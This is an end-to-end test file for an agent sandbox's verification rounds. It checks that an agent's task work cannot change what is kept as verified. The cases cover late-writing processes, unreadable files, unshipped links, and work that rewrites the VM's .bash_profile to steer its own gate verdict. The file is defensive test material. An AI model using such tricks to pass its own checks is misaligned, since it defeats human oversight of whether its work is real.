      expect(done.proof).toMatchObject({ state: "checked", verified: false });
      expect((await docker("exec", herVm, "cat", `/work/tasks/${done.task}/app.txt`)).stdout).toBe("one\n");
      placement();
    });

    /*
     * Own-task gates, step 2: her own task's gates in rounds of their own, each run of them in a VM of its own beside her
     * VM, as another node's task's are beside its task's VM. Its work runs in her VM, and its changes stay in her worktree.
     */
    test("her own task's gates run in a VM of each round's own beside hers, never in hers, and it is verified", async () => {
      const { done, herVm, placement } = await ownTask("TASK_REAL");
      expect(done).toMatchObject({ status: "done", verified: true, error: null, assignee: "ada" });
      placement();
      expect((await docker("exec", herVm, "cat", `/work/tasks/${done.id}/result-real.txt`)).stdout).toBe("real\n");
    });

    test("her own task's gate that installs a dependency of the registry's takes it from the install cache filled from her VM, offline, and passes", async () => {
      if (!LATE.TASK_DEPS) {
        const { manifest, lock } = await lockfile({ "is-odd": "3.0.1" });
        LATE.TASK_DEPS = written({ "package.json": manifest, "bun.lock": lock, "odd.test.ts": ODD_TEST });
      }
      const { done, calls, placement } = await ownTask("TASK_DEPS", ["bun install --frozen-lockfile && bun test odd.test.ts"]);
      const fills = calls.filter((c) => / run .*sbx-fill-/.test(c.line));
      console.log(`  ${runtime}, her own task's install cache: its fills: ${fills.length}`);
      expect(done).toMatchObject({ status: "done", verified: true, error: null });
      expect(fills.length).toBeGreaterThan(0);
      placement();
    });

    /*
     * Own-task gates, step 3, and the review of own-gates-2's OG2-1: what is kept of her own task was read from her
     * worktree after its binding's last read, so a process her work left changed what was kept as verified. Now it is made
     * in its last round's VM from where her work began and the tree its gates judged, its patch checked there: the file
     * her process adds late is no part of it.
     */
    test("her own task whose work leaves a process to change her worktree and what is kept, after its binding's last read, keeps the tree its gates judged", async () => {
      const { done, herVm, placement } = await ownTask("TASK_OWN_LATE");
      console.log(`  ${runtime}, her late-writing task: ${done.status}, verified ${done.verified}: ${(done.output.split("\n").find((line) => line.startsWith("Changes:")) ?? "no Changes line").slice(0, 200)}`);
      expect(done.verified).toBe(true);
      // (Its late writer fired, changing her worktree after the node's last read of it: else this shows nothing.)
      expect((await docker("exec", herVm, "test", "-s", "/work/.zz-og3-late.done")).status).toBe(0);
      // (Moved, or mid-write as the node read it again, which says the same: one note. Ultra's deploy of 7900c7d7.)
      expect(done.output).toContain("(its worktree moved, or couldn't be read, after its gates judged it; nothing of that is kept: what is kept is the tree they judged)");
      // What was kept is the tree its gates judged: nothing the late writer wrote, in its patch or its shipment.
      const kept = await keptJustTheWork(herVm, done.output);
      expect(kept.patch).not.toContain("zz-late");
      expect(kept.patch).not.toContain("tampered");
      placement();
    });

    // Ultra's deploy of main 7900c7d7: her worktree read again after her gates judged it, and failing (here every time: her
    // work's file made unreadable after the node's pack), is said in the one note a move makes, and keeps the tree they
    // judged, as a move does.
    test("her own task whose worktree can't be read again after her gates judged it says so in the one note a move makes, and keeps the tree they judged", async () => {
      const { done, herVm, placement } = await ownTask("TASK_OWN_UNREAD");
      try {
        console.log(`  ${runtime}, her unreadable task: ${done.status}, verified ${done.verified}: ${(done.output.split("\n").find((line) => line.startsWith("Workspace:")) ?? "no Workspace line").slice(0, 300)}`);
        expect(done.verified).toBe(true);
        // (Her file was made unreadable after the node's pack: else this shows nothing.)
        expect((await docker("exec", herVm, "test", "-s", "/work/.zz-unread.done")).status).toBe(0);
        expect(done.output).toContain("(its worktree moved, or couldn't be read, after its gates judged it; nothing of that is kept: what is kept is the tree they judged)");
        expect(done.output).not.toContain("couldn't be read in its VM");
        await keptJustTheWork(herVm, done.output);
        placement();
      } finally {
        // (Her file given back now, not in 20 s: nothing of hers stays unreadable for the tests after.)
        await docker("exec", herVm, "bash", "--noprofile", "--norc", "-c", `f=/work/tasks/${done.id}/result-real.txt; if [ -e "$f" ]; then chmod 644 "$f"; fi`);
      }
    });

    /*
     * The review of own-gates-3's OG3-1: her own task with no gates had no run of them, and so no round. `on` kept it from
     * her worktree, read after its binding's last read, so a process its work left wrote into what was kept as verified
     * (zz-og3-nogates: 78 writes in Kata, 69 in runc, zz-late in its patch and manifest). Its review now makes its round as
     * it begins, and what is kept is made there from the tree that round holds.
     */
    test("her own task with no gates has its round made as its review begins: what is kept is the tree it holds, never what her work's process writes after (OG3-1)", async () => {
      const { done, herVm, placement } = await ownTask("TASK_OG3_LATE_NOGATES", []);
      const fired = (await docker("exec", herVm, "cat", "/work/.zz-og3-nogates.done")).stdout.trim().split("\n").filter(Boolean);
      console.log(`  ${runtime}, her task with no gates: ${done.status}, verified ${done.verified}; its writer fired ${fired.length} time(s): ${(done.output.split("\n").find((line) => line.startsWith("Changes:")) ?? "no Changes line").slice(0, 200)}`);
      expect(done.verified).toBe(true);
      // (Its writer fired, changing her worktree after the round took its tree and before its binding's last read.)
      expect(fired.length).toBeGreaterThan(0);
      expect(done.output).toContain("(its worktree moved, or couldn't be read, after its review's round took it; nothing of that is kept: what is kept is the tree its round holds)");
      const kept = await keptJustTheWork(herVm, done.output);
      expect(kept.patch).not.toContain("zz-late");
      placement();
    });

    /*
     * The review of own-gates-3's OG3-5: a shipment carries files and deletions alone, so work that adds a link shipped
     * without it, verified though it was. Its round's check, in the round's VM with its own git, now applies the shipment
     * too, and such work isn't verified: kept to read, and offered to ship by nothing.
     */
    test("her own task whose work adds a link, which no shipment carries, isn't verified: kept to read from its round, offered to ship by nothing (OG3-5)", async () => {
      const { done } = await ownTask("TASK_OG3_LINK");
      console.log(`  ${runtime}, her task that adds a link: ${done.status}, verified ${done.verified}, error ${String(done.error).slice(0, 200)}`);
      // (As every task that isn't verified ends: failed, saying why.)
      expect(done).toMatchObject({ status: "failed", verified: false, error: "what ships of it doesn't make the tree its gates judged, as a shipment carries no link or gitlink: it leaves out link.txt (a link)" });
      expect(done.output).toContain("Not verified: what ships of it doesn't make the tree its gates judged, as a shipment carries no link or gitlink: it leaves out link.txt (a link)");
      expect(done.output).not.toContain("A pull request, on your word");
      const kept = await keptOf(done.output);
      expect(kept.manifest.files.map((f) => f.path)).toEqual(["result-real.txt"]);
      expect(kept.patch).toContain("link.txt");
    });

    test("a task handed to beta's agent with no gates has its round made as its review begins: what is kept is made there (OG3-1)", async () => {
      const { done, herVm } = await handOff("TASK_REAL", []);
      expect(done).toMatchObject({ phase: "ended", status: "done", error: null });
      expect(done.proof).toMatchObject({ verified: true });
      await keptJustTheWork(herVm, done.output);
    });

    /*
     * Own-task gates, step 3: her own task in shadow (Agent.rounds "shadow"), as an agent's is before its rounds are
     * switched on: its gates in her VM decide, and what is kept of it is read from her worktree; its rounds run beside
     * them, each gate as a user of its own on a copy of the tree they began on, and what they'd keep made in the last.
     * What came of them, and what they took, is kept with its record: the price of switching them on.
     */
    test("her own task in shadow is decided in her VM, its rounds beside it coming out as her VM's, at a price kept with its record", async () => {
      await pair.callB("saveAgent", { id: "ada", name: "Ada", role: "engineer", rounds: "shadow" });
      try {
        const { done, herVm, calls } = await ownTask("TASK_REAL");
        const shadow = done.record?.shadow;
        console.log(`  ${runtime}, her task in shadow: ${done.status}, verified ${done.verified}; its rounds: ${JSON.stringify(shadow)}`);
        expect(done).toMatchObject({ status: "done", verified: true, error: null });
        expect(done.record).toMatchObject({ gatesIn: "vm", proof: { before: [1], after: [0] }, shadow: { before: [1], after: [0], same: true, moved: false } });
        expect(shadow!.tree).toMatch(/^[0-9a-f]{40}$/);
        expect(shadow!.seconds).toBeGreaterThan(0);
        expect(shadow && "why" in shadow).toBe(false);
        // Its gates ran in her VM and in its rounds' VMs both; what is kept was read in hers, and nothing of the rounds'.
        const named = (line: string) => new RegExp(`${PREFIX}sbx-[0-9a-f]+`).exec(line)?.[0] ?? "";
        const rounds = new Set(calls.filter((c) => c.kind === "run-gate").map((c) => named(c.line)));
        const gatesIn = new Set(calls.filter((c) => c.kind === "gate").map((c) => (named(c.line) === herVm ? "hers" : rounds.has(named(c.line)) ? "round's" : "other")));
        expect([...gatesIn].sort()).toEqual(["hers", "round's"]);
        expect(done.output).toContain("Changes: 1 file");
        expect(done.output).not.toContain("made in its round's VM");
        // (What ships is today's, kept from her VM, really kept: nothing of the rounds'. OG3-3.)
        const id = /Changes: 1 file, kept as (art_[A-Za-z0-9_-]{22})\. /.exec(done.output)?.[1];
        expect(id ?? "nothing kept").toMatch(/^art_/);
        const { entries } = await pair.callB<{ entries: { resource: string; target: string; detail?: string | null }[] }>("ledger");
        const line = entries.find((e) => e.resource === "artifact" && e.target === id)?.detail ?? "";
        expect(line).toContain(" bytes from sandbox ");
        expect(line).not.toContain("made in its round");
      } finally {
        await pair.callB("saveAgent", { id: "ada", name: "Ada", role: "engineer", rounds: "on" });
      }
    });

    /*
     * Own-task gates, step 3, the review of own-gates-3's OG3-2: her own task whose work changed nothing said "Changes:
     * could not be read" in on, its round's check refusing an empty patch; in shadow, the same refusal was a failure of
     * its rounds, counted against the clean week. Now it says "Changes: none", and shadow counts nothing against them.
     */
    test("her own task whose work changes nothing is verified with its changes none, in its round; in shadow nothing of it counts against its rounds", async () => {
      const on = await ownTask("TASK_OG3_NOCHANGE", ["test -f README.md"]);
      expect(on.done).toMatchObject({ status: "done", verified: true, error: null });
      expect(on.done.output).toContain("Changes: none");
      expect(on.done.output).not.toContain("could not be read");
      expect(on.done.record).toMatchObject({ gatesIn: "rounds" });
      await pair.callB("saveAgent", { id: "ada", name: "Ada", role: "engineer", rounds: "shadow" });
      try {
        const shadow = await ownTask("TASK_OG3_NOCHANGE", ["test -f README.md"]);
        console.log(`  ${runtime}, her unchanged task in shadow: ${JSON.stringify(shadow.done.record?.shadow)}`);
        expect(shadow.done).toMatchObject({ status: "done", verified: true, error: null });
        expect(shadow.done.output).toContain("Changes: none");
        expect(shadow.done.record).toMatchObject({ gatesIn: "vm", shadow: { same: true, moved: false } });
        expect("why" in shadow.done.record!.shadow!).toBe(false);
      } finally {
        await pair.callB("saveAgent", { id: "ada", name: "Ada", role: "engineer", rounds: "on" });
      }
    });

    /*
     * Own-task gates, step 2: an own task's gates ran in its agent's VM under the login profile its work can write there,
     * so the work chose their verdict, as R8-3 found of another node's task's VM; and with rounds, the node's read of its
     * worktree's tree, that decides what its round judges, still ran there under that profile (as did the binding's
     * reads, its review's evidence and its changes). Now its gates run in rounds and each of those reads is by no
     * profile: what the work wrote answers for nothing. (Last of hers: her profile is put back after it.)
     */
    test("her own task whose login profile answers for its gate and names the tree its round judges comes back as its gates find its worktree: not verified", async () => {
      const { herVm } = await her();
      const home = (script: string) => docker("exec", herVm, "bash", "--noprofile", "--norc", "-c", script);
      expect((await home('if [ -e "$HOME/.bash_profile" ]; then cp -p "$HOME/.bash_profile" "$HOME/.bash_profile.e2e-kept"; fi')).status).toBe(0);
      try {
        const { done, gates, placement } = await ownTask("TASK_OWN_PROFILE");
        console.log(`  its gates, as its trail says them:\n    ${gates.join("\n    ")}`);
        // (Its work did write the profile: else this proves nothing.)
        expect((await home('grep -qF "tree?index" "$HOME/.bash_profile"')).status).toBe(0);
        console.log(`  ${runtime}, her profile's task: ${done.status}, verified ${done.verified}: ${done.error ?? ""}`.slice(0, 300));
        expect(done.verified).toBe(false);
        expect((await docker("exec", herVm, "test", "-e", `/work/tasks/${done.id}/result-real.txt`)).status).not.toBe(0);
        placement();
      } finally {
        await home('if [ -e "$HOME/.bash_profile.e2e-kept" ]; then mv -f "$HOME/.bash_profile.e2e-kept" "$HOME/.bash_profile"; else rm -f "$HOME/.bash_profile"; fi');
      }
    });
  });
}
